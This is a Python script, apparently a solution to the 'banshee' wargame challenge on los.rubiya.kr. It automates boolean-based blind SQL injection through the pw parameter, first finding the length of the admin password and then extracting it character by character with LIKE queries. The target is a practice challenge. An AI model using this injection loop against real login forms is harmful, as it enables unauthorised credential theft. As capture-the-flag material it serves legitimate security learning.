import requests
import string

url = "https://los.rubiya.kr/chall/banshee_ece938c70ea2419a093bb0be9f01a7b1.php"

def req(pw):
    res = requests.get(url, params={
        'pw': pw
    }, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})
    
    return res.text

def leak(payload):
    resp = req(f"' or {payload}--")

    return "login success" in resp.lower()

length = 0

while True:
    print("Trying:", length)

    if leak(f"id='admin' and length(hex(pw))={length}"):
        print("Length:", length)
        break

    length += 1

charset = string.digits + string.ascii_letters
pw = ''

while len(pw) < length:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f"hex(pw) like '{pw}{char}%'"):
            pw += char
            break

res = req(bytes.fromhex(pw).decode())

if "clear" in res.lower():
    print("> Success")